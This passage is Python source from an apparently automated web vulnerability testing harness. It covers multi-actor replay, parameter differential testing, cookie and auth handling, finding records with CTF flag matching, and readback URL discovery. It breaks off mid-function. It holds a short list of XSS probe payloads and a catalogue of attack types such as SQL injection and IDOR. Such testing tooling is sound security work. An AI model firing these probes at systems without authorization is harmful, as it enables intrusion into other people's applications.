#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""L2 四类通用确定性执行原语（multi_actor_replay / state_snapshot_diff / param_differential / passive_http_audit）。"""
from __future__ import annotations

import contextlib
import copy
import functools
import hashlib
import json
import math
import os
import re
import sys
import threading
import time
import types
import urllib.parse
import uuid

_HERE = os.path.dirname(os.path.abspath(__file__))
_MVP = os.path.join(os.path.dirname(_HERE), "mvp")
for _p in (_HERE, _MVP):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import auth             # noqa: E402
import authz_queue      # noqa: E402
import confidentiality  # noqa: E402
import contracts        # noqa: E402
import evidence_assert  # noqa: E402
import l0_recon as _l0  # noqa: E402
import l2_guards        # noqa: E402
import outputs          # noqa: E402
import ownership        # noqa: E402
import rate_breaker as _rate_breaker  # noqa: E402
import state            # noqa: E402
import tools            # noqa: E402

_SEC_HEADERS = ("x-frame-options", "content-security-policy", "x-content-type-options", "referrer-policy", "strict-transport-security", "permissions-policy")
_SQLI_NEUTRAL = "parallaxdsqlineutral"
_XSS_CANDIDATES = (
    ("event_attribute", "<img src=x onerror=alert(1)>"),
    ("svg_onload", "<svg onload=alert(1)>"),
    ("case_bypass", "<ScRiPt>alert(1)</ScRiPt>"),
    ("body_event", "<body onpageshow=alert(1)>"),
)


def _safe_json_loads(raw):
    if not raw or not isinstance(raw, str):
        return None
    try:
        return json.loads(raw)
    except (ValueError, TypeError):
        return None

def _lower_headers(headers):
    return {str(k).lower(): str(v) for k, v in headers.items()} if (headers and hasattr(headers, "items")) else {}

def _extract_set_cookies(resp):
    import slot_asserts as _sa
    raw_hdrs = getattr(getattr(resp, "raw", None), "headers", None)
    vals = list(raw_hdrs.getlist("Set-Cookie") or ()) if (raw_hdrs is not None and hasattr(raw_hdrs, "getlist")) else []
    if not vals:
        hdrs = getattr(resp, "headers", None) or {}
        sc = hdrs.get("Set-Cookie") or hdrs.get("set-cookie")
        vals = sc if isinstance(sc, list) else ([sc] if isinstance(sc, str) else [])
    return [part for v in vals if isinstance(v, str) and v.strip() for part in _sa._split_set_cookie_header(v)]

def _actor_from_resolved(identity_id, resolved, auth_mode="stateless_or_none"):
    iid = str(identity_id or "anonymous")
    return {
        "identity_id": iid, "is_anonymous": iid == "anonymous",
        "role": resolved["role"], "role_source": resolved["role_source"],
        "team": resolved["team"], "team_source": resolved["team_source"],
        "echo_suppressed": bool(resolved.get("echo_suppressed")),
        "principal_verified": bool(resolved.get("verified")),
        "conflicts": resolved["conflicts"],
        "auth_mode": str(auth_mode or "stateless_or_none"), "claims": resolved["claims"],
    }

def _actor_dict(identity_id, runtime, *, origin=None):
    iid = str(identity_id or "anonymous")
    rt = runtime if isinstance(runtime, dict) else {}
    auth_cap = rt.get("auth_cap") if isinstance(rt.get("auth_cap"), dict) else {}
    auth_ctx = rt.get("auth_context") if isinstance(rt.get("auth_context"), dict) else {}
    task_auth = rt.get("task_auth") if isinstance(rt.get("task_auth"), dict) else None
    ident_rec = auth.select_identity_record(iid, task_auth=task_auth, auth_context=auth_ctx, origin=origin)
    return _actor_from_resolved(iid, auth.resolve_principal(ident_rec or {}), auth_cap.get("mode"))

def _confidentiality_baseline_enabled():
    return os.environ.get("FX_CONFIDENTIALITY_BASELINE", "1") != "0"

def _cookie_applies_to_url(cookie_dict, req_url):
    if not isinstance(cookie_dict, dict) or not req_url:
        return True
    import slot_asserts as _sa
    try:
        sp = urllib.parse.urlsplit(str(req_url))
    except ValueError:
        return True
    scheme, host, path = (sp.scheme or "http").lower(), (sp.hostname or "").lower(), (sp.path or "/")
    if cookie_dict.get("secure") and scheme != "https":
        return False
    dom = str(cookie_dict.get("domain") or "").strip().lstrip(".").lower()
    if dom and host and not _sa._domain_matches(dom, host):
        return False
    return bool(_sa._cookie_path_matches_req(str(cookie_dict.get("path") or "/").strip() or "/", path))

def _absorb_cookie_items(raw_by_name, order, items):
    for c in items or ():
        if isinstance(c, dict) and c.get("name"):
            if not (cname := str(c["name"]).strip()):
                continue
            if cname not in raw_by_name:
                raw_by_name[cname] = dict(c)
                order.append(cname)
            else:
                cur = raw_by_name[cname]
                for k in ("httponly", "secure", "samesite", "domain", "path"):
                    if cur.get(k) in (None, "", False) and c.get(k) not in (None, "", False):
                        cur[k] = c.get(k)
        elif isinstance(c, str) and c.strip():
            if (cname := c.split("=", 1)[0].strip()) and cname not in raw_by_name:
                raw_by_name[cname] = {"name": cname}
                order.append(cname)

def _classify_auth_scheme(auth_val="", api_key_val=""):
    if av := str(auth_val or "").strip():
        la = av.lower()
        return True, ("Bearer" if la.startswith("bearer ") else ("Basic" if la.startswith("basic ") else "other"))
    return (True, "api-key") if str(api_key_val or "").strip() else (False, "")

def _enrich_assertion_context(ctx, task, *, default_baseline_factory=None, baseline_enabled=True, profile=None, flag_regex=None):
    if isinstance(task, dict):
        for opt_key in ("authorization_basis", "confidentiality_baseline", "delegation", "config_baseline"):
            val = task.get(opt_key)
            if val is not None and (opt_key != "authorization_basis" or val):
                ctx[opt_key] = val
        ab = task.get("authorization_basis")
        has_explicit_conf = isinstance(ab, dict) and str(ab.get("kind") or ab.get("basis_kind") or "").strip() == "baseline_confidentiality"
        if default_baseline_factory is not None and "confidentiality_baseline" not in task and "confidentiality_baseline" not in ctx and not has_explicit_conf and baseline_enabled:
            ctx["confidentiality_baseline"] = default_baseline_factory()
            ctx["confidentiality_baseline_source"] = "default"
    if profile and "profile" not in ctx:
        ctx["profile"] = profile
    if flag_regex and "flag_regex" not in ctx:
        ctx["flag_regex"] = flag_regex
    return ctx

def _merged_actor_cookies(actor_id, runtime):
    rt = runtime if isinstance(runtime, dict) else {}
    task_auth = rt.get("task_auth") if isinstance(rt.get("task_auth"), dict) else {}
    auth_ctx = rt.get("auth_context") if isinstance(rt.get("auth_context"), dict) else {}
    sessions = task_auth.get("sessions") if isinstance(task_auth.get("sessions"), dict) else {}
    sess = sessions.get(actor_id) if isinstance(sessions.get(actor_id), dict) else {}
    raw_by_name, order = {}, []
    for src in (task_auth.get("identities"), auth_ctx.get("identities")):
        for ident in (src or ()):
            if isinstance(ident, dict) and ident.get("identity_id") == actor_id:
                id_sess = ident.get("session") if isinstance(ident.get("session"), dict) else {}
                _absorb_cookie_items(raw_by_name, order, id_sess.get("cookies"))
    _absorb_cookie_items(raw_by_name, order, sess.get("cookies"))
    return [raw_by_name[n] for n in order]

def _pick_session_cookie_flags(cookies_list):
    import slot_asserts as _sa
    session_cookies = [
        (cname, c, _sa._is_session_cookie(cname))
        for c in (cookies_list or ())
        if isinstance(c, dict) and c.get("name") and (cname := str(c["name"]).strip()) and cname.lower() not in _sa._NON_SESSION_COOKIES
    ]
    if not session_cookies:
        return [], {}
    best_name, best_c, _ = min(
        session_cookies,
        key=lambda item: (0 if item[2] else 1, 1 if str(item[1].get("samesite") or "").strip().lower() in ("strict", "lax") else 0),
    )
    return [n for n, _, _ in session_cookies], {
        "name": best_name, "httponly": bool(best_c.get("httponly")), "secure": bool(best_c.get("secure")),
        "samesite": best_c.get("samesite"), "domain": best_c.get("domain") or "", "path": best_c.get("path") or "/",
    }

def _session_cookies_for(actor_id, runtime, req_url=""):
    applicable = [c for c in _merged_actor_cookies(actor_id, runtime) if isinstance(c, dict) and c.get("name") and (not req_url or _cookie_applies_to_url(c, req_url))]
    cookie_names = {str(c["name"]).strip(): "<present>" for c in applicable if str(c["name"]).strip()}
    _, session_flags = _pick_session_cookie_flags(applicable)
    return cookie_names, session_flags

def _extract_auth_presented_for_ctx(actor_id, req_headers, cookie_names, resp, runtime):
    ap = getattr(resp, "auth_presented", None) if resp is not None else None
    if isinstance(ap, dict):
        return {"has_cookie": bool(ap.get("has_cookie")), "has_authorization": bool(ap.get("has_authorization")), "scheme": str(ap.get("scheme") or "")}
    wire_hdrs = getattr(getattr(resp, "request", None), "headers", None) if resp is not None else None
    has_wire = wire_hdrs is not None and hasattr(wire_hdrs, "items")
    low = _lower_headers(wire_hdrs) if has_wire else {}
    for k, v in (req_headers or {}).items():
        low.setdefault(str(k).lower(), str(v))
    has_auth, scheme = _classify_auth_scheme(low.get("authorization"), low.get("x-api-key") or low.get("x-auth-token"))
    has_cookie = bool((low.get("cookie") or "").strip()) if has_wire else bool((low.get("cookie") or "").strip() or cookie_names)
    if not has_auth and not has_wire and actor_id and actor_id != "anonymous":
        rt = runtime if isinstance(runtime, dict) else {}
        task_auth = rt.get("task_auth") if isinstance(rt.get("task_auth"), dict) else {}
        auth_ctx = rt.get("auth_context") if isinstance(rt.get("auth_context"), dict) else {}
        sessions = task_auth.get("sessions") if isinstance(task_auth.get("sessions"), dict) else {}
        sess = sessions.get(actor_id) if isinstance(sessions.get(actor_id), dict) else {}
        s_low = _lower_headers(sess.get("headers") if isinstance(sess.get("headers"), dict) else {})
        has_auth, scheme = _classify_auth_scheme(s_low.get("authorization"), s_low.get("x-api-key") or s_low.get("x-auth-token"))
        if not has_auth:
            for ident in (task_auth.get("identities") or auth_ctx.get("identities") or ()):
                if isinstance(ident, dict) and ident.get("identity_id") == actor_id:
                    id_sess = ident.get("session") if isinstance(ident.get("session"), dict) else {}
                    if isinstance(bearer := id_sess.get("bearer"), str) and bearer and bearer != "<redacted>":
                        has_auth, scheme = True, "Bearer"
                    break
    return {"has_cookie": bool(has_cookie), "has_authorization": bool(has_auth), "scheme": scheme}

def _build_ctx(task, *, actor_id="anonymous", req_method="GET", req_url="", req_headers=None,
               req_body=None, resp=None, baseline=None, contrast=None,
               differential=None, snapshots=None, runtime=None, extra=None):
    import slot_asserts as _sa
    rt = runtime if isinstance(runtime, dict) else {}
    hdrs = _lower_headers(getattr(resp, "headers", None) if resp is not None else {})
    cookie_names, session_flags = _session_cookies_for(actor_id, rt, req_url=req_url)
    session_only_names = [n for n in cookie_names if n.lower() not in _sa._NON_SESSION_COOKIES]
    auth_presented = _extract_auth_presented_for_ctx(actor_id, req_headers, cookie_names, resp, rt)
    merged_extra = dict(extra) if isinstance(extra, dict) else {}
    if session_only_names and "session_cookie_names" not in merged_extra:
        merged_extra["session_cookie_names"] = session_only_names
    if session_flags and "session_cookie_flags" not in merged_extra:
        merged_extra["session_cookie_flags"] = session_flags
    merged_extra.setdefault("cookie_session", bool(session_only_names))
    ctx = evidence_assert.build_assertion_context(
        task=task, actor=_actor_dict(actor_id, rt, origin=(contracts.url_origin(req_url) if req_url else "")),
        request={"method": req_method, "url": req_url, "headers": dict(req_headers or {}), "cookies": dict(cookie_names) if auth_presented["has_cookie"] else {}, "auth_presented": auth_presented, "body": req_body},
        response={"status": getattr(resp, "status_code", None) if resp is not None else None, "headers": hdrs, "set_cookies": _extract_set_cookies(resp) if resp is not None else [], "content_type": hdrs.get("content-type", ""), "body": (getattr(resp, "text", None) or "") if resp is not None else ""},
        baseline=baseline, contrast=contrast, differential=differential, snapshots=snapshots, extra=merged_extra or None,
    )
    return _enrich_assertion_context(
        ctx, task, default_baseline_factory=confidentiality.default_baseline,
        baseline_enabled=_confidentiality_baseline_enabled(), profile=rt.get("profile"), flag_regex=rt.get("flag_regex"),
    )

def _emit_t2_enabled():
    return os.environ.get("FX_ASSERT_EMIT_T2", "1") != "0"

def _verdict_attempt_fields(verdict):
    v = verdict if isinstance(verdict, dict) else {}
    out = {
        "assert_tier": v.get("tier"), "assert_terminal": bool(v.get("terminal", True)),
        "assert_missing": list(v.get("missing") or []), "assert_proposition": dict(v.get("proposition") or {}),
        "assert_supported": bool(v.get("supported")), "assert_passed": bool(v.get("passed")),
        "assert_reason": str(v.get("reason") or ""),
    }
    if v.get("authz_lane"):
        out["authz_lane"] = v["authz_lane"]
    if v.get("authz_capped_to_t2"):
        out["authz_capped_to_t2"] = True
    if v.get("ctf_flag_matched"):
        out["ctf_flag_matched"] = True
    if v.get("ctf_flag_value"):
        out["ctf_flag_value"] = str(v["ctf_flag_value"])
    return out

def _pin_task_resource(verdict, endpoint):
    if not isinstance(verdict, dict):
        return verdict
    prop = verdict.get("proposition")
    if not isinstance(prop, dict):
        prop = {}
        verdict["proposition"] = prop
    if endpoint:
        prop["resource"] = str(endpoint)
    return verdict

def _project_assert_fields(att, finding=None):
    if att.get("assert_error"):
        for k, val in (("assert_tier", None), ("assert_terminal", False), ("assert_missing", []), ("assert_proposition", {}), ("assert_supported", False), ("assert_passed", False), ("assert_state", "not_evaluated")):
            att.setdefault(k, val)
        return att
    tier = att.get("assert_tier")
    if tier not in evidence_assert.VERDICT_TIERS:
        tier = evidence_assert.TIER_T3 if att.get("assert_passed") else (evidence_assert.TIER_T1 if att.get("assert_supported") else evidence_assert.TIER_UNIMPLEMENTED)
        att["assert_tier"] = tier
    att.setdefault("assert_terminal", True)
    att.setdefault("assert_missing", [])
    att.setdefault("assert_proposition", {})
    att.setdefault("assert_supported", tier != evidence_assert.TIER_UNIMPLEMENTED)
    att.setdefault("assert_passed", tier == evidence_assert.TIER_T3)
    if tier in evidence_assert.TIER_TO_ASSERT_STATE:
        att["assert_state"] = evidence_assert.TIER_TO_ASSERT_STATE[tier]
    if isinstance(finding, dict):
        f_tier = finding.get("tier") if finding.get("tier") in evidence_assert.VERDICT_TIERS else tier
        finding.setdefault("tier", f_tier)
        finding.setdefault("assert_supported", f_tier != evidence_assert.TIER_UNIMPLEMENTED)
        finding.setdefault("assert_passed", f_tier == evidence_assert.TIER_T3)
        finding.setdefault("missing", list(att.get("assert_missing") or []) if f_tier != evidence_assert.TIER_T3 else [])
        finding.setdefault("proposition", dict(att.get("assert_proposition") or {}))
        if f_tier == evidence_assert.TIER_T3:
            finding.setdefault("confidence", "confirmed")
        elif f_tier == evidence_assert.TIER_T2:
            finding.setdefault("confidence", "needs_validation")
            finding.setdefault("review_state", "needs_confirm")
    return att

_T2_ATTACK_LABELS = {
    "unauth_access": "未授权访问", "idor": "水平/对象越权（IDOR）", "func_authz": "垂直功能越权",
    "auth_bypass": "认证绕过", "sensitive_file": "敏感/备份文件暴露", "cookie_flags": "会话 Cookie 安全属性缺失",
    "csrf": "跨站请求伪造（CSRF）", "sqli": "SQL 注入", "xss": "XSS（跨站脚本）",
    "ssti": "服务端模板注入", "upload": "文件上传", "state_change": "业务状态变更",
    "mass_assignment": "批量赋值（Mass Assignment）", "stale_session": "撤销/注销后旧会话重放",
}

def _suspected_finding(task, *, attack, endpoint, method, reason, verdict, evidence_ref, evidence_refs, body, request_body=None, source="harness:multi_actor_replay"):
    missing = [str(x) for x in (verdict.get("missing") or []) if str(x).strip()]
    if not evidence_ref or not missing:
        return None
    prop = dict(verdict.get("proposition") or {})
    prop.setdefault("principal", str(task.get("identity_id") or "anonymous"))
    prop.setdefault("action", str(method or "GET").upper())
    prop["resource"] = str(endpoint or prop.get("resource") or "")
    prop.setdefault("expected", None)
    prop["observed"] = str(prop.get("observed") or verdict.get("observation") or reason or "")
    label = _T2_ATTACK_LABELS.get(str(attack or "").strip().lower(), str(attack or "finding"))
    return {
        "task_id": task.get("task_id"), "attack": attack, "endpoint": endpoint, "target": endpoint, "method": method,
        "title": f"{label}（{attack or 'finding'}）：{endpoint or ''}（待核实：{missing[0][:60]}）"[:220],
        "model_evidence": str(body or "")[:600], "request": {"method": method, "url": endpoint, "body": request_body},
        "response_short": str(body or "")[:200], "evidence_ref": evidence_ref,
        "evidence_refs": list(dict.fromkeys(evidence_refs or [])), "source": source,
        "tier": evidence_assert.TIER_T2, **({"authz_lane": verdict["authz_lane"]} if verdict.get("authz_lane") else {}),
        "confidence": "needs_validation", "assert_passed": False, "assert_supported": True,
        "assert_reason": reason, "proposition": prop, "missing": missing, "review_state": "needs_confirm", "outputs": {},
    }

def _t2_finding_for(task, verdict, *, attack, endpoint, method, reason, evidence_ref, evidence_refs, body, request_body=None, source=""):
    if not isinstance(verdict, dict) or verdict.get("tier") != evidence_assert.TIER_T2 or not _emit_t2_enabled() or not (isinstance(task, dict) and task.get("task_id")):
        return None
    return _suspected_finding(task, attack=attack, endpoint=endpoint, method=method, reason=reason, verdict=verdict, evidence_ref=evidence_ref, evidence_refs=evidence_refs, body=body, request_body=request_body, source=source)

def _append_attempt(att, attempts_out):
    if attempts_out is not None:
        att["attempt_no"] = len(attempts_out) + 1
        attempts_out.append(_project_assert_fields(att))

def _is_valid_finding(finding):
    return isinstance(finding, dict) and bool(finding.get("task_id")) and bool(finding.get("title"))

def _finalize_finding_and_attempts(task, finding_builder, pending_attempts, attempts_out):
    finding = finding_builder()
    if not _is_valid_finding(finding):
        return None
    if attempts_out is not None and pending_attempts:
        base_no = len(attempts_out)
        for idx, att in enumerate(pending_attempts, 1):
            att["attempt_no"] = base_no + idx
            _project_assert_fields(att, finding)
            attempts_out.append(att)
    return finding

def _commit_confirmed_finding(task, pending_attempts, attempts_out, *, attack, endpoint, method, title, model_evidence, request, response_short, evidence_ref, evidence_refs, source, reason, verdict=None, target=None, outputs_dict=None, extra_fields=None):
    v = verdict if isinstance(verdict, dict) else {}

    def _build():
        rec = {
            "task_id": task["task_id"], "attack": attack, "endpoint": endpoint,
            "target": endpoint if target is None else target, "method": method,
            "title": str(title)[:220], "model_evidence": str(model_evidence or "")[:600],
            "request": request, "response_short": str(response_short or "")[:200],
            "evidence_ref": evidence_ref, "evidence_refs": list(evidence_refs or []),
            "source": source, "confidence": "confirmed", "assert_passed": True,
            "assert_supported": True, "assert_reason": reason, "outputs": dict(outputs_dict or {}),
        }
        if v:
            rec.update(tier=v.get("tier"), proposition=dict(v.get("proposition") or {}), missing=list(v.get("missing") or []))
            if v.get("authz_lane"):
                rec["authz_lane"] = v["authz_lane"]
            if v.get("ctf_flag_matched"):
                rec["ctf_flag_matched"] = True
            if v.get("ctf_flag_value"):
                fval = str(v["ctf_flag_value"])
                rec["ctf_flag_value"] = fval
                if fval not in rec["model_evidence"]:
                    rec["model_evidence"] = (f"{rec['model_evidence'][:440]}\n[CTF Flag] {fval}" if rec["model_evidence"] else f"[CTF Flag] {fval}")[:600]
        if extra_fields:
            rec.update(extra_fields)
        return rec

    return _finalize_finding_and_attempts(task, _build, pending_attempts, attempts_out)

def _jwt_role_from_headers(hdrs):
    if isinstance(hdrs, dict):
        authz = next((str(v).strip() for k, v in hdrs.items() if str(k).lower() == "authorization"), "")
        if authz.lower().startswith("bearer ") and len(parts := authz.split(None, 1)[1].strip().split(".")) == 3:
            if isinstance(pl := evidence_assert._b64url_json(parts[1]), dict):
                return str(pl.get("role") or "").strip().lower(), (pl.get("is_admin") is True)
    return "", False

def _iter_materialised_origin_identities(auth_ctx, ep_origin, *, include_derived=True, check_sess_origin=True):
    if not ep_origin or not isinstance(auth_ctx, dict):
        return
    allowed_sources = ("human-hot-inject", "derived-artifact") if include_derived else ("human-hot-inject",)
    for item in auth_ctx.get("identities") or ():
        if not isinstance(item, dict) or (not include_derived and item.get("source") == "derived-artifact"):
            continue
        iid = str(item.get("identity_id") or "").strip()
        if not iid or iid == "anonymous" or contracts.url_origin(str(item.get("origin") or auth_ctx.get("origin") or "")) != ep_origin:
            continue
        if not (auth._is_verified_record(item.get("verified")) or item.get("source") in allowed_sources):
            continue
        sess_obj = item.get("session") if isinstance(item.get("session"), dict) else {}
        if check_sess_origin and sess_obj.get("origin") and contracts.url_origin(str(sess_obj.get("origin"))) != ep_origin:
            continue
        try:
            hdrs_m, cookies_m = auth.materialise(sess_obj)
        except (AttributeError, KeyError, TypeError):
            continue
        yield iid, item, (hdrs_m or {}), (cookies_m or [])

_READBACK_JSON_URL_KEYS = ("url", "location", "read_url", "readback_url", "view_url", "href", "path", "redirect")
_READBACK_HTML_HREF_RE = re.compile(r"""<a\b[^>]*\bhref\s*=\s*["']([^"'#\s]{1,200})["']""", re.I)

def extract_response_readback_urls(endpoint, *, status=None, headers=None, body="", allow_static=False):
    ep = tools.normalize_url(endpoint or "")
    ep_origin = contracts.url_origin(ep)
    if not ep or not ep_origin:
        return []
    out, seen = [], set()

    def _add(raw):
        if not isinstance(raw, str) or not (clean := raw.strip().split("#", 1)[0].strip()) or contracts.has_placeholders(clean):
            return
        try:
            cand = urllib.parse.urljoin(ep, clean)
        except ValueError:
            return
        if contracts.url_origin(cand) != ep_origin:
            return
        cand_norm = tools.normalize_url(cand)
        cpath = contracts.url_path(cand_norm)
        if not allow_static and contracts.STATIC_EXT_RE.search(cpath) and not cpath.lower().endswith((".html", ".htm")):
            return
        if cand_norm and cand_norm not in seen:
            seen.add(cand_norm)
            out.append(cand_norm)

    if loc := (_lower_headers(headers) if isinstance(headers, dict) else {}).get("location"):
        _add(loc)
    parsed = _safe_json_loads(body) if isinstance(body, str) and body.lstrip().startswith("{") else None
    if isinstance(parsed, dict):
        for box in [parsed] + [parsed[k] for k in ("data", "item", "result", "comment", "record", "file", "upload", "attachment") if isinstance(parsed.get(k), dict)]:
            for k in _READBACK_JSON_URL_KEYS:
                _add(box.get(k))
    elif isinstance(body, str) and "<a" in body.lower():
        for href in _READBACK_HTML_HREF_RE.findall(body)[:12]:
            _add(href)
    return out

def discover_readback_candidates(task, endpoint, *, write_resp=None, runtime=None, allow_static=False):
    ep = tools.normalize_url(endpoint or "")
    ep_origin = contracts.url_origin(ep)
    if not ep or not ep_origin:
        return []
    out, seen = [], set()

    def _add(u):
        if isinstance(u, str) and u.strip() and (nu := tools.normalize_url(u.strip().split("#", 1)[0])):
            if not contracts.has_placeholders(nu) and contracts.url_origin(nu) == ep_origin and nu not in seen:
                seen.add(nu)
                out.append(nu)

    if write_resp is not None:
        for u in extract_response_readback_urls(ep, status=getattr(write_resp, "status_code", None), headers=dict(getattr(write_resp, "headers", None) or {}), body=getattr(write_resp, "text", None) or "", allow_static=allow_static):
            _add(u)
    for u in contracts.resolve_explicit_readback_urls(task, ep)[0]:
        _add(u)
    l0_eps = runtime.get("l0_endpoints") if isinstance(runtime, dict) else None
    if l0_eps is None and isinstance(runtime, dict) and runtime.get("rundir"):
        try:
            l0_eps = state.read(runtime["rundir"], "l0")
        except Exception:                                         # noqa: BLE001
            l0_eps = None
    if isinstance(l0_eps, list):
        ep_segs = [s for s in contracts.url_path(ep).split("/") if s]
        ep_ids = {s for s in ep_segs if contracts.looks_like_object_id(s)}
        ep_leaf = next((s.lower() for s in reversed(ep_segs) if not contracts.looks_like_object_id(s)), "")
        for item in l0_eps:
            if not isinstance(item, dict):
                continue
            im, iu = str(item.get("method") or "GET").upper(), str(item.get("url") or "").strip()
            if im not in ("GET", "VIEW") or not iu or contracts.url_origin(iu) != ep_origin:
                continue
            if im != "VIEW" and (item.get("json_like") or "json" in str(item.get("content_type") or "").lower()):
                continue
            ipath = contracts.url_path(iu)
            if (not allow_static and contracts.STATIC_EXT_RE.search(ipath)) or not (isegs := [s for s in ipath.split("/") if s]):
                continue
            if (ep_ids and (ep_ids & {s for s in isegs if contracts.looks_like_object_id(s)})) or (ep_leaf and len(ep_leaf) >= 3 and isegs[-1].lower() == ep_leaf):
                _add(iu)
    if inferred := _infer_readback_url(task, ep):
        _add(inferred)
    ep_parts = urllib.parse.urlsplit(ep)
    ep_path = ep_parts.path.rstrip("/")
    if "/" in ep_path.lstrip("/") and (ep_parent := ep_path.rsplit("/", 1)[0]) and ep_parent != ep_path:
        _add(urllib.parse.urlunsplit((ep_parts.scheme, ep_parts.netloc, ep_parent, "", "")))
    _add(ep.split("?", 1)[0])
    return out

def _read_snapshot_text(req_fn, audit_fn, rundir, url, source):
    if not url or req_fn is None:
        return "", None, "", ""
    try:
        r = req_fn("GET", url, timeout=10, allow_redirects=False)
    except Exception:                                             # noqa: BLE001
        return "", None, "", ""
    body, st = r.text or "", getattr(r, "status_code", None)
    ct = _lower_headers(getattr(r, "headers", None)).get("content-type", "")
    ref, _, _ = audit_fn(rundir, method="GET", url=url, status=st, body=body[:2000], identity=getattr(r, "identity_used", None), source=source)
    return body, st, ref or "", ct

def _contract_value(task, key, default=""):
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    val = rc.get(key)
    return val if val not in (None, "") else default

def _flatten_form_field_value(v):
    if isinstance(v, bool):
        return "true" if v else "false"
    if isinstance(v, (dict, list, tuple)):
        return json.dumps(v, ensure_ascii=False, default=str)
    return "" if v is None else str(v)

def _multipart_files_for_contract(contract):
    rc = contract if isinstance(contract, dict) else {}
    fields = contracts.sanitize_param_names(rc.get("file_fields") or (), max_items=4) or (["file"] if rc.get("has_file_input") is True else [])
    return {fld: (f"parallax_probe_{fld}.txt", b"parallax_placeholder", "text/plain") for fld in fields}

def _encode_carrier_kwargs(enc: str, payload, mp_files=None):
    mp_files = mp_files or {}
    if enc == "form" and isinstance(payload, dict):
        has_nested = any(isinstance(v, dict) or (isinstance(v, (list, tuple)) and any(isinstance(x, (dict, list, tuple)) for x in v)) for v in payload.values())
        fp = {str(k): _flatten_form_field_value(v) for k, v in payload.items()} if has_nested else {k: ("true" if v is True else ("false" if v is False else v)) for k, v in payload.items()}
        return {"data": fp}, urllib.parse.urlencode(fp, doseq=True), {"data": dict(fp)}
    if enc == "multipart" and isinstance(payload, dict):
        fnames = set(mp_files.keys())
        fd = {str(k): _flatten_form_field_value(v) for k, v in payload.items() if str(k) not in fnames}
        return {"data": fd or None, **({"files": mp_files} if mp_files else {})}, json.dumps({"fields": fd, "files": sorted(fnames)}, ensure_ascii=False), {"data": dict(fd)}
    if enc == "json_unicode":
        ub = encode_json_unicode_values(payload if isinstance(payload, (dict, list, tuple)) else {})
        return {"data": ub.encode("utf-8"), "headers": {"Content-Type": "application/json"}}, ub, {"data": ub, "headers": {"Content-Type": "application/json"}}
    jb = copy.deepcopy(payload) if isinstance(payload, (dict, list)) else {}
    return {"json": jb}, json.dumps(jb, ensure_ascii=False, default=str), {"json": jb}

def _write_request_variants(task, payload):
    t = task if isinstance(task, dict) else {}
    if isinstance(payload, list):
        kw, ab, _ = _encode_carrier_kwargs("json", payload)
        return [("json", kw, ab)]
    p_dict = dict(payload) if isinstance(payload, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    ct = str(_contract_value(t, "content_type", "")).lower()
    form_first = bool("x-www-form-urlencoded" in ct or (not ct and (t.get("form_page") or _contract_value(t, "form_page", ""))))
    is_mp = bool("multipart/form-data" in ct or (not ct and (rc.get("has_file_input") is True or rc.get("file_fields"))))
    has_nested = any(isinstance(v, dict) or (isinstance(v, (list, tuple)) and any(isinstance(x, (dict, list, tuple)) for x in v)) for v in p_dict.values())
    j_kw, j_ab, _ = _encode_carrier_kwargs("json", p_dict)
    f_kw, f_ab, _ = _encode_carrier_kwargs("form", p_dict)
    json_var, form_var = ("json", j_kw, j_ab), ("form", f_kw, f_ab)
    if is_mp:
        m_kw, m_ab, _ = _encode_carrier_kwargs("multipart", p_dict, _multipart_files_for_contract(rc))
        return [("multipart", m_kw, m_ab), json_var, form_var]
    if has_nested and ("json" in ct or isinstance(rc.get("graphql_op"), dict)):
        return [json_var]
    return [form_var, json_var] if form_first else [json_var, form_var]

def _first_write_send_kwargs(task, payload, *, prefer_json=False):
    variants = _write_request_variants(task, payload)
    if prefer_json:
        for enc, kw, audit_body in variants:
            if enc == "json":
                return kw, audit_body, enc
    enc, kw, audit_body = variants[0]
    return kw, audit_body, enc

def _structured_write_payload(rc, param, value):
    return contracts.build_structured_write_payload(rc, param, value) if (isinstance(rc, dict) and contracts.structured_mutation_enabled()) else (None, "")

def _mutated_path_url(endpoint, rc, param, value):
    return contracts.mutate_url_path_param(endpoint, rc, param, value) if (isinstance(rc, dict) and endpoint) else None

def _param_is_path_target(endpoint, rc, param, method):
    if not isinstance(rc, dict) or not endpoint or not param:
        return False
    q_names = set(contracts.sanitize_param_names(rc.get("query_params") or ()))
    try:
        actual_q = {k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(endpoint).query, keep_blank_values=True)}
    except ValueError:
        actual_q = set()
    if param in q_names or param in actual_q or (method in contracts.WRITE_METHODS and param in set(contracts.sanitize_param_names(rc.get("body_params") or ()))) :
        return False
    return any(name == param for name, _ in contracts.path_param_targets(endpoint, rc))

def mutate_get_or_path_url(endpoint, rc, param, value, method="GET", *, keep_fragment=False):
    if _param_is_path_target(endpoint, rc, param, method) and (path_url := _mutated_path_url(endpoint, rc, param, value)):
        return path_url
    parts = urllib.parse.urlsplit(endpoint)
    q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
    q[param] = value
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q, doseq=True), parts.fragment if keep_fragment else ""))

def collect_task_param_candidates(task, endpoint: str, rundir: str | None, *, obs_q=(), obs_b=()):
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    try:
        q_names = [k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(endpoint).query, keep_blank_values=True)] if endpoint else []
    except ValueError:
        q_names = []
    focus = contracts.sanitize_param_names(t.get("focus_params") or ())
    need = contracts.sanitize_param_names(t.get("need_params") or ())
    wm_params = []
    if rundir:
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(t))
            wm_params = contracts.sanitize_param_names(wm.get("known_params") or ()) if isinstance(wm, dict) else []
        except Exception:                                         # noqa: BLE001
            wm_params = []
    leaf_names = contracts.body_leaf_param_names(rc.get("body_leaf_pointers") or ())
    ordered_leaf = [n for n in leaf_names if n.lower() not in ("query", "variables")] + [n for n in leaf_names if n.lower() in ("query", "variables")]
    path_names = [name for name, _ in contracts.path_param_targets(endpoint, rc) if name]
    raw_rc_q, raw_rc_b = contracts.sanitize_param_names(rc.get("query_params") or ()), contracts.sanitize_param_names(rc.get("body_params") or ())
    return {
        "focus": focus, "need": need, "wm_params": wm_params, "q_names": q_names,
